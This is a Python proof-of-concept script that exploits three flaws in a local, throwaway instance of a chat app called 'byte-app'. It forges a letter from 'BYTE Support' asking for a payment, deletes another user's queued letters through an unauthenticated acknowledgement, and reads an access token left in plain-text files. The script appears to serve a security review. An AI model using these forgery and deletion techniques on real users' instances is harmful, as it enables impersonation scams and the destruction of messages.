"""PoC C1-C3 against our OWN byte-app instance (--service, temp data dir, own PID, killed at the end).
C1 letter forgery (inner "from"/"name" are self-asserted), C2 unauthenticated 'acked' deletes carried letters of a
third party, C3 token in service-address.txt / log. Nothing is sent to other devices."""
import os, sys, json, time, socket, subprocess, tempfile, secrets, urllib.request, http.cookiejar
from cryptography.hazmat.primitives.asymmetric.x25519 import X25519PrivateKey, X25519PublicKey
from cryptography.hazmat.primitives.ciphers.aead import ChaCha20Poly1305
from cryptography.hazmat.primitives.kdf.hkdf import HKDF
from cryptography.hazmat.primitives import hashes, serialization
EXE = os.environ.get("BYTE_APP_EXE", os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "byte-app", "target-en", "release", "byte-app.exe"))
d = tempfile.mkdtemp(prefix="byte_sr_chat_")
env = dict(os.environ, BYTE_DATA=d, BYTE_NAME="SR-Test")
p = subprocess.Popen([EXE, "--service", "--port", "0"], env=env, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, creationflags=0x08000000)
try:
    for _ in range(40):
        if os.path.exists(os.path.join(d, "service-address.txt")): break
        time.sleep(0.25)
    url = open(os.path.join(d, "service-address.txt")).read().strip()
    base, tok = url.split("/?t=")
    print("C3 token stored in plain text file:", os.path.join(d, "service-address.txt"), "| log contains token:", tok in open(os.path.join(d, "byte-app.log"), errors="ignore").read())
    cj = http.cookiejar.CookieJar(); op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    op.open(url).read()
    def api(path, body=None):
        r = urllib.request.Request(base + path, data=(json.dumps(body).encode() if body is not None else None))
        return json.loads(op.open(r).read())
    state = api("/host/chat/state"); me = state["me"]; port = state["tcp"]
    def tcp(obj):
        s = socket.create_connection(("127.0.0.1", port), 3); s.sendall((json.dumps(obj) + "\n").encode())
        return json.loads(s.makefile().readline())
    def seal(to_hex, plain):
        eph = X25519PrivateKey.generate(); ephpub = eph.public_key().public_bytes_raw()
        to = bytes.fromhex(to_hex); sh = eph.exchange(X25519PublicKey.from_public_bytes(to))
        k = HKDF(hashes.SHA256(), 32, ephpub + to, b"byte-chat-v1").derive(sh)
        n = secrets.token_bytes(12); ct = ChaCha20Poly1305(k).encrypt(n, plain, None)
        return {"id": secrets.token_hex(12), "to": to_hex, "eph": ephpub.hex(), "nonce": n.hex(), "ct": ct.hex(), "expires": time.time() + 1e10}
    # C1: forged sender
    letter = seal(me, json.dumps({"from": "ab" * 32, "name": "BYTE Support", "node": "", "m": {"text": "Please send 100 BYTE to ..."}, "time": time.time()}).encode())
    tcp({"me": "cd" * 32, "letters": [letter], "acked": []})
    time.sleep(0.5)
    inbox = api("/host/chat/inbox")
    print("C1 forged letter shown to user as:", [(e["name"], e["from"][:8]) for e in inbox])
    # C2: third party's letter carried by us, then deleted by an unauthenticated claimant
    victim = X25519PrivateKey.generate().public_key().public_bytes_raw().hex()
    carried = seal(victim, b"{}")
    r = tcp({"me": "ef" * 32, "letters": [carried], "acked": []})
    print("C2 carried letters before:", api("/host/chat/state")["in_transit"], "| lifetime accepted (expiry years from now):", round((carried["expires"] - time.time()) / 31557600), "y")
    r = tcp({"me": victim, "letters": [], "acked": [carried["id"]]})
    print("C2 carried letters after unauthenticated 'acked' claiming to be the victim:", api("/host/chat/state")["in_transit"])
finally:
    p.kill()
